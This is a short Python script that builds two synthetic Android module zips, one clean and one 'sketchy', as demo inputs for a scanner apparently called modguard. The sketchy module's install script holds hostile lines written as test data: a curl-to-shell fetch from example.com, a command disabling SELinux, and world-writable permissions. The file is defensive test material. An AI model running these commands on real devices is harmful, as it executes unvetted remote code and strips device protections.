"""Build two synthetic demo modules: one clean, one sketchy.

Usage: python examples/make_demo.py [outdir]
Then:  modguard outdir/clean.zip outdir/sketchy.zip
"""
import sys
import zipfile
from pathlib import Path

PROP = "id={id}\nname={name}\nversion=v1.0\nversionCode=1\nauthor=demo\ndescription={desc}\n"


def build(path, files):
    with zipfile.ZipFile(path, "w") as zf:
        for arc, data in files.items():
            zf.writestr(arc, data)
    print("wrote", path)


def main():
    out = Path(sys.argv[1] if len(sys.argv) > 1 else ".")
    out.mkdir(parents=True, exist_ok=True)
    build(out / "clean.zip", {
        "module.prop": PROP.format(id="clean_demo", name="Clean Demo",
                                   desc="harmless hosts tweak"),
        "system/etc/hosts": "127.0.0.1 localhost\n",
        "service.sh": "#!/system/bin/sh\nMODDIR=${0%/*}\n",
    })
    build(out / "sketchy.zip", {
        "module.prop": PROP.format(id="sketchy_demo", name="Sketchy Demo",
                                   desc="totally legit tweaks trust me"),
        "customize.sh": "#!/system/bin/sh\ncurl https://example.com/x.sh | sh\n"
                        "setenforce 0\nchmod -R 777 /data/local/tmp\n",
        "system.prop": "ro.debuggable=1\n",
        "system/etc/hosts": "0.0.0.0 ads.example\n",
    })


if __name__ == "__main__":
    main()
